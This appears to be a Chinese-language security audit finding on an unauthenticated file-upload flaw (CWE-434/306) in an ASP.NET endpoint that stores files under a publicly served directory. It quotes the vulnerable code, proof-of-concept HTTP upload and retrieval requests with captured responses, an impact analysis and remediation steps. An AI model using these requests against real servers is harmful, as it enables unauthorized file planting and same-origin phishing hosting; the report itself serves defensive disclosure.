# C-4 未授权文件上传 + 同源静态托管

| 项 | 值 |
|---|---|
| **严重性** | Critical (CVSS 3.1 估算 9.1 — `AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:H/A:H`) |
| **漏洞类型** | CWE-434 危险类型文件上传 / CWE-306 关键功能缺失认证 |
| **前置条件** | **无**，完全未授权 |
| **影响** | 未授权向 Web 服务器写入文件，并经同源静态目录对外提供 |
| **位置** | `src/www.Controllers/Upload_File.cs:14-250`（整个类无鉴权） |
| **PCAP** | `pcap/C4-unauthenticated-upload.pcapng`（13.6 KB） |
| **执行日志** | `pcap/C4-unauthenticated-upload.log` |
| **重放脚本** | `probe_C4.sh` |
| **状态** | 已在本地实例复现 |

---

## 1. 漏洞代码

`Upload_File.cs` 的 `Post()` 从头到尾**没有任何 `Get_UserName()` 检查**：

```csharp
[Route("AJAX/Upload_File.ashx")]
[ApiController]
public class Upload_File : ControllerBase
{
    [HttpPost]
    public async Task<string> Post()
    {
        // ... 直接开始 switch (Cate)
```

三个 `Cate` 分支都落盘到 `wwwroot` 下：

| Cate | 落盘位置 | 扩展名白名单 |
|---|---|---|
| `Xls_In` | `wwwroot/HRTL_Temp/` | `xls, xlsx, csv` |
| `File` | `wwwroot/Customers_File/` | `m4a, mp3, mov, mp4, xls, doc, ppt, png, pdf, rar, zip, jpg, gif, bmp, txt, wmv, pptx, xlsx, docx, jpeg, 7z` |
| `Img` | `wwwroot/Customers_File/` | `jpg, jpeg, gif, png`（经 GDI+ 压缩） |

`Cate=File` 的落盘（`Upload_File.cs:96-135`）：

```csharp
IFormFile formFile3 = HttpContext.Request.Form.Files[0];
string text6 = Path.Combine(AppContext.BaseDirectory, "wwwroot", "Customers_File");
Directory.CreateDirectory(text6);
string extension3 = Path.GetExtension(formFile3.FileName);
switch (extension3.ToLower().Replace(".", ""))
{
    case "txt": case "pdf": case "docx": ...
        string newName = Guid.NewGuid().ToString("N") + extension3;   // 文件名重命名
        string filePath = Path.Combine(text6, newName);
        using (FileStream stream = System.IO.File.Create(filePath))
            await formFile3.CopyToAsync(stream);
        h_File.UpLoad_File("Customers_File/" + newName, filePath, isFile: true, fileName2);
```

文件名虽然是 GUID，但**内容与扩展名（在 22 种白名单内）完全由攻击者决定**，且目录 `wwwroot/Customers_File` 被 `Program.cs` 的 `UseStaticFiles()` 直接对外提供。

## 2. 利用与证据

**PCAP 中两个 POST + 一个 GET，全部无 Cookie：**

```http
# ① 未授权上传
POST /AJAX/Upload_File.ashx HTTP/1.1
Content-Type: multipart/form-data; boundary=------------------------IFg22BTeNHRaDE8EFlQdOL

------... Content-Disposition: form-data; name="Cate"

File
------... Content-Disposition: form-data; name="file"; filename="c4poc.txt"
Content-Type: text/plain

audit-poc-C4 payload Mon Dec  7 19:25:03     2026
------...--
```

```json
{"Cate":"OK","Content":"c4poc.txt$:$29ba0f9b09ac461fbcb58a43147a4602.txt"}
```

```http
# ② 未授权取回
GET /Customers_File/29ba0f9b09ac461fbcb58a43147a4602.txt HTTP/1.1
Host: 127.0.0.1:8088
```

```
200
audit-poc-C4 payload Mon Dec  7 19:25:03     2026
```

```http
# ③ 另一个分支（Img，走 GDI+ 压缩链路）同样未授权
POST /AJAX/Upload_File.ashx
Cate=Img&file=@c4.png
→ {"Cate":"OK","Content":"3d8febc3e5de4fe9b827764bee83f567.png"}
```

PCAP 实际解码：

```
POST  /AJAX/Upload_File.ashx                                    multipart/form-data; boundary=...IFg22BTeNHRaDE8EFlQdOL
GET   /Customers_File/29ba0f9b09ac461fbcb58a43147a4602.txt
POST  /AJAX/Upload_File.ashx                                    multipart/form-data; boundary=...mZtKcDB8r9P8zB9CjXWGQd
```

## 3. 危害

- **未授权占用磁盘**：`FormOptions.MultipartBodyLengthLimit = 1073741824`（`Program.cs:24`，1 GB），配合无限次上传可耗尽磁盘；
- **同源内容托管**：上传内容与 Vue SPA 同源同域，可作为钓鱼诱饵（`pdf`/`docx`/`zip` 均在白名单），且 `txt` 可直接承载凭据诱导文本；
- **配合 C-7 可突破扩展名限制**：C-7 已证明 `GPSSign_Img` 分支可通过 `UserName` 路径穿越把**任意扩展名、任意字节**写入应用根目录与 `wwwroot`，因此这里的 22 项白名单只是"C-4 这一条路径"的限制，不是系统级防护；
- **配合 H-9**：`Img` 与 `GPSSign_Img` 分支把攻击者字节交给原生 GDI+ 解析器；
- 通常作为"落地 payload 的跳板"：即使当前无直接 RCE，已具备"投递 → 托管 → 诱导访问"的完整能力。

## 4. 修复

1. **加鉴权**：所有上传分支必须 `await sc.Get_UserName()` 非空，并对目标资源做归属校验；
2. **上传目录移出 Web 根**：存到 `AppContext.BaseDirectory/uploads/`（非 `wwwroot`），通过受控下载接口提供，响应必须带
   `Content-Disposition: attachment` + `X-Content-Type-Options: nosniff`；
3. **内容嗅探而非只看扩展名**：对图片做真实解码校验（并修复 H-9 的原生解析面）、对文档校验魔数；
4. **限制体积与频率**：`MultipartBodyLengthLimit` 降到业务合理值（如 20 MB），并加按账号/按 IP 配额；
5. **`Cate` 用枚举白名单**，拒绝未知值（当前 `switch` 有 default 但落盘逻辑分散）；
6. 图片处理改用内存流 + 沙箱化解码，避免写入攻击者可控路径（见 C-7）。
